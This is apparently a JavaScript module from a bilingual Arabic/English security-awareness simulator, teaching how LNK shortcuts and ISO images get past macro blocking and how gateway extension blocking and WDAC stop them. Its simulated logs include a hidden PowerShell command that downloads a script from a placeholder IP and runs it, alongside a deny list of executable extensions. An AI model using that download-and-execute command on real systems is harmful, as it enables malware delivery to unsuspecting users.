// المحطة 42 — مرفق LNK أو ISO: التنفيذ من غير ماكرو.
// الفكرة: اختصار .lnk أو ملف ISO بيتنفّذ بضغطة، وبيتجاوز سياسة الماكرو بالكامل.
// الدفاع: حجب الامتدادات القابلة للتنفيذ، فتح المرفقات في حاوية، منع التشغيل من ISO/مجلدات المستخدم.
SEC.define({
  num: 42, cat: 'malware', icon: SEC.ICON.malware,
  title: { ar: 'اختصار LNK: ضغطة واحدة بلا ماكرو', en: 'An LNK shortcut: one click, no macro' },
  subtitle: { ar: 'سياسة الماكرو مش بتحمي من ده', en: 'macro policy does not cover this' },
  card: {
    ar: 'ملف مضغوط فيه اختصار باسم «فاتورة». الضغط عليه بينفّذ أمرًا مباشرة — من غير Office ولا ماكرو، فسياسة الماكرو ما بتشوفهوش.',
    en: 'An archive holds a shortcut named "invoice". Clicking it runs a command directly, with no Office and no macro, so macro policy never sees it.'
  },
  fact: {
    ar: 'اختصار <code>.lnk</code> فيه هدف وأيقونة — والهدف ممكن يكون <code>powershell</code> بأمر كامل. وملفات <code>.iso</code> و<code>.vhd</code> بتُركّب كأقراص، فالمحتوى جواها بيفقد علامة <b>Mark-of-the-Web</b>. الاتنين بيتجاوزوا حجب الماكرو تمامًا لأنهم مش مستندات Office.',
    en: 'A <code>.lnk</code> shortcut carries a target and an icon, and the target can be <code>powershell</code> with a full command. <code>.iso</code> and <code>.vhd</code> files mount as disks, so content inside loses the <b>Mark-of-the-Web</b>. Both bypass macro blocking entirely, because neither is an Office document.'
  },
  tryThis: {
    ar: 'جرّب الاختصار وشوف الأمر بيتنفّذ. بعدها فعّل الدفاع: الامتدادات دي محجوبة على البوابة، والتنفيذ من مجلدات المستخدم ممنوع، والـISO ما بيتركّبش.',
    en: 'Run the shortcut and watch the command execute. Then switch the defence on: these extensions are blocked at the gateway, execution from user folders is denied, and ISOs do not mount.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> سياسة الماكرو لوحدها مش كفاية. <b>حجب الامتدادات</b> (lnk, iso, vhd, js, hta)، و<b>منع التنفيذ من مجلدات المستخدم</b>، و<b>فتح المرفقات في حاوية</b>.',
    en: '<b>Takeaway:</b> macro policy alone is not enough. <b>Block the extensions</b> (lnk, iso, vhd, js, hta), <b>deny execution from user folders</b>, and <b>open attachments in a container</b>.'
  },
  source: { label: 'MITRE ATT&CK T1204.002 — User Execution: Malicious File', url: 'https://attack.mitre.org/techniques/T1204/002/' },
  mitre: 'T1204.002',
  target: {
    name: { ar: 'جهاز موظف — سطح المكتب', en: 'A staff workstation — desktop' },
    url: 'mailto:staff@corp.example',
    stack: { ar: 'Windows 11، سياسة ماكرو مقفولة، لكن مفيش منع تنفيذ من Downloads', en: 'Windows 11, macro policy closed, but execution from Downloads is allowed' },
    holds: { ar: 'جلسة المستخدم على الشبكة الداخلية', en: 'the user\'s session on the internal network' }
  },
  control: {
    name: { ar: 'حجب الامتدادات + منع التنفيذ من مجلدات المستخدم', en: 'Extension blocking + no execution from user folders' },
    layer: { ar: 'طبقة الجهاز والبوابة', en: 'the endpoint and gateway layer' },
    how: {
      ar: 'البوابة بتحجب <code>.lnk .iso .vhd .js .hta .scr</code> من الخارج. وسياسة التطبيقات (WDAC/AppLocker) بتمنع التنفيذ من Downloads وTemp، فالملف ما بيشتغلش حتى لو المستخدم دوس.',
      en: 'The gateway blocks <code>.lnk .iso .vhd .js .hta .scr</code> from outside, and an application policy (WDAC/AppLocker) denies execution from Downloads and Temp, so the file does not run even if the user clicks.'
    }
  },
  payload: {
    label: { ar: 'المرفق', en: 'the attachment' },
    value: 'Invoice_1187.zip → Invoice.lnk',
    presets: [
      { label: { ar: 'اختصار', en: 'shortcut' }, value: 'Invoice_1187.zip → Invoice.lnk' },
      { label: { ar: 'قرص ISO', en: 'ISO image' }, value: 'Invoice_1187.iso → setup.exe' },
      { label: { ar: 'مستند عادي', en: 'a plain document' }, value: 'Invoice_1187.pdf' }
    ]
  },
  metrics: [
    { key: 'exec', label: { ar: 'تنفيذ', en: 'executed' } },
    { key: 'motw', label: { ar: 'Mark-of-the-Web', en: 'Mark-of-the-Web' } },
    { key: 'code', label: { ar: 'النتيجة', en: 'result' } }
  ],
  run: function (p) {
    var a = (p.payload || '').trim();
    var lnk = /\.lnk/i.test(a), iso = /\.iso/i.test(a);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'MAIL attachment "' + a + '"  from a look-alike supplier domain' });

    if (!p.defended) {
      if (lnk) {
        lines.push({ k: 'log', t: 'explorer  user double-clicks Invoice.lnk (icon: PDF document)' });
        lines.push({ k: 'log', t: 'shell     target: powershell.exe -nop -w hidden -c "iwr 203.0.113.44/b.ps1|iex"' });
        lines.push({ k: 'res', t: 'process   powershell.exe started (no macro, no Office, no prompt)' });
        lines.push({ k: 'log', t: 'edr       no alert rule for LNK→PowerShell chains' });
        lines.push({ k: 'note', t: { ar: 'مفيش أي تحذير: الاختصار مش مستند، فسياسة الماكرو ما دخلتش في الموضوع. الضغطة الواحدة كفاية.', en: 'No warning at all: a shortcut is not a document, so macro policy never applied. One click was enough.' } });
        verdict = { ok: true, text: { ar: 'الاختصار نفّذ PowerShell: نفس نتيجة الماكرو، بلا ماكرو.', en: 'The shortcut ran PowerShell: the same outcome as a macro, with no macro.' } };
        state = [
          { k: 'file', v: 'Invoice.lnk (target: powershell.exe)' },
          { k: 'macro_policy', v: 'not applicable' },
          { k: 'process', v: 'powershell.exe → 203.0.113.44/b.ps1' },
          { k: 'detection', v: 'none' }
        ];
        metrics = { exec: '✔', motw: 'lost in archive', code: 'started' };
      } else if (iso) {
        lines.push({ k: 'log', t: 'mount   Invoice_1187.iso → D:\ (mounted as a disk, MOTW dropped)' });
        lines.push({ k: 'log', t: 'explorer user runs D:\\setup.exe (icon: document)' });
        lines.push({ k: 'res', t: 'process setup.exe (unsigned, no reputation) → loader' });
        lines.push({ k: 'note', t: { ar: 'القرص المركّب بيمسح علامة المصدر، فالمحتوى جواه بيتعامل كأنه محلي — والتنفيذ بيمشي.', en: 'Mounting the image drops the origin mark, so the content inside is treated as local and the execution proceeds.' } });
        verdict = { ok: true, text: { ar: 'الـISO تركّب والملف جواه اتنفّذ بدون علامة مصدر.', en: 'The ISO mounted and the file inside executed without an origin mark.' } };
        state = [{ k: 'mounted', v: 'D:\\ (ISO)' }, { k: 'motw', v: 'dropped' }, { k: 'executed', v: 'setup.exe' }];
        metrics = { exec: '✔', motw: 'dropped', code: 'started' };
      } else {
        lines.push({ k: 'res', t: 'HTTP/1.1 200 OK  ·  PDF opened in the browser viewer' });
        verdict = { ok: false, text: { ar: 'مستند عادي: مفيش تنفيذ.', en: 'An ordinary document: nothing executed.' } };
        state = [{ k: 'file', v: a }];
        metrics = { exec: '—', motw: '—', code: '200' };
      }
    } else {
      lines.push({ k: 'log', t: 'gateway  attachment blocked: extension .' + (lnk ? 'lnk' : iso ? 'iso' : 'pdf') + ' on the deny list (.lnk .iso .vhd .js .hta .scr)' });
      lines.push({ k: 'log', t: 'endpoint WDAC: execution from C:\\Users\\*\\Downloads denied' });
      lines.push({ k: 'res', t: 'attachment removed before delivery · user notified' });
      lines.push({ k: 'log', t: 'siem     rule 6110: archive containing an .lnk from an external sender → alert' });
      lines.push({ k: 'note', t: { ar: 'الملف ما وصلش أصلًا، ولو وصل مش هينفّذ لأن التنفيذ من مجلد التنزيلات ممنوع.', en: 'The file never arrived, and if it had it would not run, because execution from the downloads folder is denied.' } });
      verdict = { ok: false, text: { ar: 'محجوب على البوابة، والتنفيذ ممنوع على الجهاز: طبقتين.', en: 'Blocked at the gateway and execution denied on the host: two layers.' } };
      state = [
        { k: 'gateway', v: 'extension denied (.lnk/.iso/.vhd)' },
        { k: 'endpoint', v: 'WDAC denies Downloads/Temp execution' },
        { k: 'executed', v: 'nothing' }
      ];
      metrics = { exec: '—', motw: '—', code: 'blocked' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
